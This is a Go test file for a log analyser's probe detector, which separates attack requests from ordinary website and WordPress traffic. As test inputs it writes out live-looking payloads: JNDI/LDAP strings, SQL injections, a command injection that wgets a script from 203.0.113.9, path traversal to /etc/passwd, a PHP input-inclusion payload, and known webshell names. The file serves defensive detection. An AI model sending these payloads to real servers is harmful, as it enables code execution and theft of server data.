package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

const browserUA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36"

// req makes a stored request out of "GET /path?query 404", as the hook and the
// access log together would give it.
func req(line string) *Event {
	f := strings.Fields(line)
	e := &Event{T: 1, Host: "www.example.com", IP: "198.51.100.7", Method: f[0], UA: browserUA, Class: "host-http", Src: "both"}
	e.Path, e.Query = splitURI(f[1])
	fmt.Sscan(f[2], &e.Status)
	return e
}

func kindOf(e *Event) string {
	if r, _ := probeOf(e); r != nil {
		return r.kind
	}
	return ""
}

func ruleOf(e *Event) string {
	if r, _ := probeOf(e); r != nil {
		return r.id
	}
	return ""
}

// Every pattern finds its own example, and no other pattern takes it first.
func TestEveryPatternFindsItsExample(t *testing.T) {
	seen := map[string]bool{}
	for i := range probeRules {
		r := &probeRules[i]
		if r.id == "" || seen[r.id] || r.name == "" || len(r.like) == 0 {
			t.Errorf("pattern %d (%q): needs an id of its own, a name and an example", i, r.id)
		}
		seen[r.id] = true
		for _, like := range r.like {
			var e *Event
			if ua, ok := strings.CutPrefix(like, "UA: "); ok {
				e = req("GET / 200")
				e.UA = ua
			} else {
				e = req("GET " + like + " 404")
			}
			if got := ruleOf(e); got != r.id {
				t.Errorf("%s: its example %q is taken for %q", r.id, like, got)
			}
		}
	}
}

func TestProbesAreFound(t *testing.T) {
	for line, want := range map[string]string{
		"GET /.env 404":                                                "secret",
		"GET /api/v2/.ENV.production 404":                              "secret",
		"GET /%2eenv 404":                                              "secret",
		"GET //.git//config 404":                                       "secret",
		"GET /blog/.git/HEAD 403":                                      "secret",
		"GET /.aws/credentials 404":                                    "secret",
		"GET /wp-config.php.bak 404":                                   "secret",
		"GET /old/wp-config.txt 404":                                   "secret",
		"GET /wp-content/debug.log 403":                                "secret",
		"GET /backup.sql.gz 404":                                       "secret",
		"POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php 404": "inject",
		"POST /?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input 200":              "inject",
		"GET /index.php?s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array 404": "inject",
		"GET /?x=${jndi:ldap://203.0.113.9/a} 200":                                                "inject",
		"GET /?x=$%7B$%7Blower:j%7Dndi:ldap://203.0.113.9/a%7D 200":                               "inject",
		"GET /item?id=1%27%20UNION%20ALL%20SELECT%20NULL,NULL--%20- 200":                          "inject",
		"GET /cgi-bin/x?a=1;wget+http://203.0.113.9/m.sh 404":                                     "inject",
		"GET /ping?host=127.0.0.1%7Ccurl%20203.0.113.9 200":                                       "inject",
		"GET /../../../../etc/passwd 400":                                                         "trick",
		"GET /static/%2e%2e/%2e%2e/etc/passwd 400":                                                "trick",
		"GET /download?file=../../../../etc/passwd 200":                                           "trick",
		"GET /images/..%5c..%5cwindows%5cwin.ini 404":                                             "trick",
		"GET /cgi-bin/.%2e/.%2e/.%2e/bin/sh 400":                                                  "trick",
		"GET /admin/..;/manager/ 404":                                                             "trick",
		"GET /%c0%ae%c0%ae/%c0%ae%c0%ae/x 404":                                                    "trick",
		"GET /index.php%00.jpg 404":                                                               "trick",
		"GET /wp-login.php 404":                                                                   "wp",
		"POST /xmlrpc.php 404":                                                                    "wp",
		"GET /blog/wp-includes/wlwmanifest.xml 404":                                               "wp",
		"GET /phpmyadmin/index.php 404":                                                           "admin",
	} {
		if got := kindOf(req(line)); got != want {
			t.Errorf("%s: %q, want %q", line, got, want)
		}
	}
}

// Trap: attackers encode twice, or three times.
func TestDoubleEncodingIsRead(t *testing.T) {
	for _, line := range []string{
		"GET /%252e%252e%252f%252e%252e%252fetc%252fpasswd 404",
		"GET /static/%252e%252e%252fsettings.py 404",
		"GET /%25252e%25252e%25252fetc%25252fpasswd 404",
		"GET /view?page=%252e%252e%252f%252e%252e%252fconfig 200",
	} {
		if got := kindOf(req(line)); got != "trick" {
			t.Errorf("%s: %q, want a path trick", line, got)
		}
	}
	if got := ruleOf(req("GET /%252eenv 404")); got != "env" {
		t.Errorf("a file name encoded twice: %q", got)
	}
}

// Trap: a WordPress route has several addresses.
func TestBothFormsOfAWordPressRoute(t *testing.T) {
	for _, uri := range []string{
		"/wp-json/batch/v1", "/wp-json/batch/v1/", "/blog/wp-json/batch/v1", "/index.php/wp-json/batch/v1", "/wp-json//batch/v1",
		"/?rest_route=/batch/v1", "/?rest_route=%2Fbatch%2Fv1", "/index.php?rest_route=/batch/v1/", "/shop/?a=1&rest_route=/Batch/v1&b=2",
	} {
		if got := ruleOf(req("POST " + uri + " 207")); got != "wp-batch" {
			t.Errorf("%s: %q, want wp-batch", uri, got)
		}
	}
	for _, uri := range []string{"/wp-json/wp/v2/users", "/?rest_route=/wp/v2/users", "/wp-json/wp/v2/users/?per_page=100"} {
		if got := ruleOf(req("GET " + uri + " 200")); got != "wp-users" {
			t.Errorf("%s: %q, want wp-users", uri, got)
		}
	}
}

// Trap: the block editor uses batch/v1 itself. Its calls come from the site's
// own pages; where the referrer is not known, nothing is claimed.
func TestBlockEditorIsNoProbe(t *testing.T) {
	for _, uri := range []string{"/wp-json/batch/v1", "/?rest_route=/batch/v1", "/wp-json/wp/v2/users"} {
		e := req("POST " + uri + " 207")
		e.Ref, e.RefP = "www.example.com", "/wp-admin/post.php"
		if got := ruleOf(e); got != "" {
			t.Errorf("%s from the site's own page: %q", uri, got)
		}
		e = req("POST " + uri + " 207")
		e.Src = "log" // a host without the tag: no headers
		if got := ruleOf(e); got != "" {
			t.Errorf("%s without headers: %q", uri, got)
		}
		e = req("POST " + uri + " 207")
		e.Ref = "www.example.net"
		if got := ruleOf(e); got == "" {
			t.Errorf("%s from another site is not found", uri)
		}
	}
	if got := ruleOf(req("GET /wp-json/wp/v2/users?context=edit&per_page=100 200")); got != "" {
		t.Errorf("a signed-in program: %q", got)
	}
}

// Trap: what a working WordPress answers to everybody is no probe there.
func TestOrdinaryWordPressIsNoProbe(t *testing.T) {
	for _, line := range []string{
		"GET /wp-includes/js/dist/vendor/react.min.js?ver=18.3.1 200",
		"GET /wp-includes/js/dist/vendor/wp-polyfill.min.js 404",
		"GET /wp-includes/js/dist/block-editor.min.js 200",
		"GET /wp-login.php 200", "POST /wp-login.php 302", "GET /wp-login.php 403",
		"POST /xmlrpc.php 200", "POST /xmlrpc.php 405",
		"GET /wp-admin/install.php 200", "GET /wp-includes/wlwmanifest.xml 200",
		"POST /wp-admin/admin-ajax.php 400", "GET /wp-cron.php?doing_wp_cron=1.2 200",
		"GET /wp-json/ 200", "GET /wp-json/wp/v2/posts/12 200", "GET /wp-json/wp/v2/users/1 200", "GET /wp-json/oembed/1.0/embed?url=x 200",
		"GET /wp-config.php 200", "GET /wp-config-sample.php 200",
		"GET /wp-content/plugins/env/readme.txt 404",
	} {
		if got := ruleOf(req(line)); got != "" {
			t.Errorf("%s is taken for %q", line, got)
		}
	}
}

// Trap: an answer of 4xx says nothing by itself, whoever gets it and however often.
func TestErrorsAloneAreNoProbe(t *testing.T) {
	for _, line := range []string{
		"PROPFIND /remote.php/dav/files/anna/ 401", "GET /ocs/v2.php/apps/notifications/api/v2/notifications 401",
		"GET /remote.php/dav/files/anna/gone.txt 404", "PUT /remote.php/dav/uploads/anna/1/00001 423",
		"GET /status.php 404", "GET /index.php/apps/files/preview-service-worker.js 404", "GET /apps/theming/img/x.svg 404",
		"GET /api/ios/config 404", "GET /api/hls/0123abcd/master_playlist.m3u8 404", "POST /api/webhook/0123 404", "GET /auth/token 400",
		"GET /missing 404", "GET /old/page.php 404", "GET /robots.txt 404", "GET /favicon.ico 404", "GET /apple-touch-icon.png 404",
		"GET /.well-known/security.txt 404", "GET /.well-known/openid-configuration 404", "GET /.well-known/caldav 404", "GET /.DS_Store 404",
		"GET /config.json 404", "GET /env.js 404", "GET /manifest.json 404", "GET /asset-manifest.json 404",
		"POST /autodiscover/autodiscover.xml 404", "GET /actuator/health 404",
	} {
		if got := ruleOf(req(line)); got != "" {
			t.Errorf("%s is taken for %q", line, got)
		}
	}
}

// A person's own files, synced or looked at in a browser, may have any name.
func TestSyncedAndHostedFilesAreNoProbe(t *testing.T) {
	for _, line := range []string{
		"GET /remote.php/dav/files/anna/project/.env 200", "PUT /remote.php/dav/files/anna/project/.git/config 201",
		"PROPFIND /nextcloud/remote.php/webdav/keys/.ssh/id_rsa 207", "GET /remote.php/dav/files/anna/server-backup/etc/passwd 200",
		"GET /public.php/dav/files/abc/backup.sql 200",
		"GET /anna/app/src/branch/main/.env.example 200", "GET /anna/app/-/blob/main/docker-compose.yml 200", "GET /anna/app.git/info/refs?service=git-upload-pack 200",
	} {
		if got := ruleOf(req(line)); got != "" {
			t.Errorf("%s is taken for %q", line, got)
		}
	}
}

// Text that only looks like an attack.
func TestOrdinaryTextIsNoProbe(t *testing.T) {
	for _, line := range []string{
		"GET /search?q=sql+union+select+tutorial 200", "GET /search?q=what+is+curl 200", "GET /search?q=how+to+use+/bin/bash 200",
		"GET /files/100%2525.txt 200", "GET /a/b%2Fc 200", "GET /projects/group%2Fname/issues 200",
		"GET /blog/../img/logo.png 200", "GET /page?back=../list 200", "GET /thumb?src=../../uploads/a.jpg 200",
		"GET /login?next=%2Faccount%3Ftab%3D1%26x%3D%2525 200", "GET /announce?info_hash=%00%12%ab 200",
		"GET /tags/c%2B%2B;js 200", "GET /report?range=1;2 200", "GET /selection?union=1 200", "GET /my.environment 200", "GET /a.env.js 200",
	} {
		if got := ruleOf(req(line)); got != "" {
			t.Errorf("%s is taken for %q", line, got)
		}
	}
}

// Trap: a user agent is whatever the visitor writes. The name of a search
// engine neither helps nor hurts; only a tool that names itself counts.
func TestUserAgentClaims(t *testing.T) {
	bot := "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
	e := req("GET /.env 404")
	if e.UA = bot; ruleOf(e) != "env" {
		t.Error("a probe that calls itself Googlebot is let off")
	}
	for _, ua := range []string{bot, "", "curl/8.9.0", "python-requests/2.32", "Go-http-client/1.1", "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"} {
		e := req("GET / 404")
		if e.UA = ua; ruleOf(e) != "" {
			t.Errorf("the user agent %q alone is taken for %q", ua, ruleOf(e))
		}
	}
	e = req("GET / 200")
	if e.UA = "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))"; kindOf(e) != "tool" {
		t.Errorf("Nuclei is taken for %q", kindOf(e))
	}
	if e.UA = "${jndi:ldap://203.0.113.9/a}"; kindOf(e) != "inject" {
		t.Errorf("code in the user agent is taken for %q", kindOf(e))
	}
}

// The page says how old the list is. When this test fails the patterns were
// changed: set probeDate to that day, write it in the changelog, and then
// put the new sum here.
func TestPatternListHasItsDate(t *testing.T) {
	const date, sum = "2026-12-28", "f2dba6a1c9ada933"
	if probeDate != date || probeTableSum() != sum {
		t.Errorf("the list of %s has the sum %s, this test knows %s of %s", probeDate, probeTableSum(), sum, date)
	}
}

// record sends a request through the hook and the access log.
func record(t *testing.T, p *Pipeline, st *Store, ip, uri string, hdr map[string]string) Event {
	t.Helper()
	call(t, p, sniffJSON(ip+":4711", ip, "a.example", uri, hdr), 0)
	line := logLine(time.Now(), "GET "+uri+" 200")
	p.OnLogLine(parseLogLine(strings.Replace(line, "198.51.100.1", ip, 1), time.Local), uri)
	ev := all(st)
	if len(ev) == 0 || ev[len(ev)-1].Src != "both" {
		t.Fatalf("%s was not recorded", uri)
	}
	return ev[len(ev)-1]
}

// With store_query off, or a value left out for its name, the pattern found in
// the query is stored, never the query.
func TestProbeInAQueryThatIsNotStored(t *testing.T) {
	for _, c := range []struct {
		keep             bool
		uri, field, rule string
	}{
		{false, "/?x=$%7Bjndi:ldap://203.0.113.9/a%7D", "jndi", "jndi"},
		{false, "/?rest_route=/batch/v1", "wp-batch", "wp-batch"},
		{false, "/?file=../../../../etc/passwd", "climb", "climb"},
		{false, "/?q=ordinary", "", ""},
		{false, "/.env?x=1", "", "env"},
		{false, "/wp-json/wp/v2/users?context=edit", "-", ""}, // without its query it would look like a probe
		{true, "/?token=$%7Bjndi:ldap://203.0.113.9/a%7D", "jndi", "jndi"},
		{true, "/?x=$%7Bjndi:ldap://203.0.113.9/a%7D", "", "jndi"}, // the stored query shows it
		{true, "/?token=abc&q=1", "", ""},
	} {
		p, st := newTestPipe(t)
		p.Set(Config{StoreQuery: c.keep, RetentionDays: 90})
		e := record(t, p, st, "198.51.100.1", c.uri, nil)
		if e.Probe != c.field || ruleOf(&e) != c.rule {
			t.Errorf("store_query %v, %s: stored %q and counted as %q, want %q and %q", c.keep, c.uri, e.Probe, ruleOf(&e), c.field, c.rule)
		}
		if !c.keep && e.Query != "" || strings.Contains(e.Query, "jndi") && strings.Contains(c.uri, "token") {
			t.Errorf("%s: the query was stored: %q", c.uri, e.Query)
		}
		st.Close()
	}
}

// Behind mask_ips an address can no longer be told from its neighbours, so
// that it is one of the owner's own is noted before.
func TestOwnAddressIsNotedBeforeItIsMasked(t *testing.T) {
	for _, mask := range []bool{true, false} {
		st := openStore(t, t.TempDir())
		p := NewPipeline(Config{StoreQuery: true, MaskIPs: mask, OwnIPs: []string{"203.0.113.7", "2001:db8:1::/48"}}, &GeoDB{}, nil, st)
		for ip, own := range map[string]bool{"203.0.113.7": true, "203.0.113.8": false} {
			if e := record(t, p, st, ip, "/", nil); e.Own != (own && mask) {
				t.Errorf("mask_ips %v, %s: own is %v", mask, ip, e.Own)
			}
		}
	}
}

func TestOwnIPsAreChecked(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "config.json"), []byte(`{"own_ips": ["203.0.113.7", "203.0.113.0/33"]}`), 0o600)
	if c := loadConfig(dir); !strings.Contains(c.Err, "own_ips") || !strings.Contains(c.Err, "203.0.113.0/33") {
		t.Errorf("an entry that is no address: %q", c.Err)
	}
	os.WriteFile(filepath.Join(dir, "config.json"), []byte(`{"own_ips": ["203.0.113.7", " 2001:db8:1::/48 "]}`), 0o600)
	if c := loadConfig(dir); c.Err != "" || c.Warn != "" || len(c.OwnIPs) != 2 {
		t.Errorf("a good list: %+v", c)
	}
}

// Pages and files of programs that are installed on purpose.
func TestInstalledSoftwareIsNoProbe(t *testing.T) {
	for _, r := range []string{
		"GET /types/credentials.json 200", // the editor of an automation program
		"GET /anna/site/commits/branch/main/docker-compose.yml 200", "GET /anna/site/blame/branch/main/.env.example 200",
		"GET /anna/site/media/branch/main/backup.sql 200", "GET /anna/site/_edit/main/.npmrc 200", "GET /api/v1/repos/anna/site/contents/.npmrc 200",
		"GET /anna/site/-/blame/main/.npmrc 200", "GET /anna/site/-/commits/main/docker-compose.yml 200", "GET /anna/site/-/edit/main/.env.example 200",
		"GET /api/raw/old/dump.sql 200", "POST /api/tus/site/.env 201", "GET /lib/0a1b/file/site/docker-compose.yml 200",
		// not there, but of a program that is
		"GET /jenkins/job/app/lastSuccessfulBuild/api/json 404", "GET /phpmyadmin/themes/pmahomme/img/x.png 404", "GET /cgi-bin/photo/thumb/7 404",
	} {
		if p, _ := probeOf(req(r)); p != nil {
			t.Errorf("%s: taken for %q", r, p.name)
		}
	}
	for _, r := range []string{"GET /credentials.json 404", "GET /jenkins/ 404", "GET /phpmyadmin/index.php 404", "GET /cgi-bin/luci/;stok=/locale 404", "GET /solr/admin/info/system 404"} {
		if p, _ := probeOf(req(r)); p == nil {
			t.Errorf("%s: not found", r)
		}
	}
}

// The name of a tool inside another word is another program.
func TestToolNamesAreWholeWords(t *testing.T) {
	for ua, want := range map[string]bool{"OpenMaps/5.1": false, "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)": true, "masscan-ng/1.3": true, "Mozilla/5.0 zgrab/0.x": true, "Nikton/2": false} {
		if got := parseUA(ua).probe != nil; got != want {
			t.Errorf("%s: %v", ua, got)
		}
	}
}

// Ways around a pattern that cost a sender nothing.
func TestSmallChangesDoNotHideAProbe(t *testing.T) {
	for uri, id := range map[string]string{
		"/wp-json/wp/v2/users?xcontext=edit":             "wp-users",
		"/wp-json/wp/v2/users?context=edit&context=view": "wp-users",
		"/?rest.route=/batch/v1":                         "wp-batch",
		"/?rest_route=/x&rest_route=/batch/v1":           "wp-batch",
		"/?rest%5froute=/batch/v1":                       "wp-batch",
		"/?id=1%0aunion%0aselect%0a1,2,3":                "sql",
		"/?id=1%09union%09all%09select%091,2":            "sql",
		"/?id=1+union+select+null--+-":                   "sql",
	} {
		p, q := splitURI(uri)
		if r, _ := findProbe(p, q, ""); r == nil || r.id != id {
			t.Errorf("%s: %v, want %s", uri, r, id)
		}
	}
	p, q := splitURI("/wp-json/wp/v2/users?per_page=9&context=edit")
	if r, _ := findProbe(p, q, ""); r != nil {
		t.Errorf("the editor's own list of users: %s", r.id)
	}
}

// Scripts that intruders leave on a server to come back. Others look for them
// under the names they are known by, a hundred and more in a row.
func TestNamesOfHackingScripts(t *testing.T) {
	for _, line := range []string{"GET /alfanew.php7 404", "GET /wp-content/uploads/Alfa-Rex.php 404", "POST /wp-conflg.php 404", "GET /wp-admin/moddofuns.php 302", "GET /blog/lock360.php 200", "GET /xmrlpc.php 404"} {
		if p, in := probeOf(req(line)); p == nil || p.id != "webshell" || p.kind != kindDoor || !in {
			t.Errorf("%s: %v", line, p)
		}
	}
	for _, line := range []string{"GET /about.php 404", "GET /file.php 404", "GET /admin.php 404", "GET /alfa.php 200", "GET /gecko.php 200", "GET /wp-load.php 200", "GET /gecko.html 200", "GET /blog/gecko-new 200", "GET /alfa.php.html 200",
		"GET /remote.php/dav/files/anna/alfa.php 200", "GET /anna/site/src/branch/main/wso.php 200"} {
		if p, _ := probeOf(req(line)); p != nil {
			t.Errorf("%s: taken for %q", line, p.name)
		}
	}
}
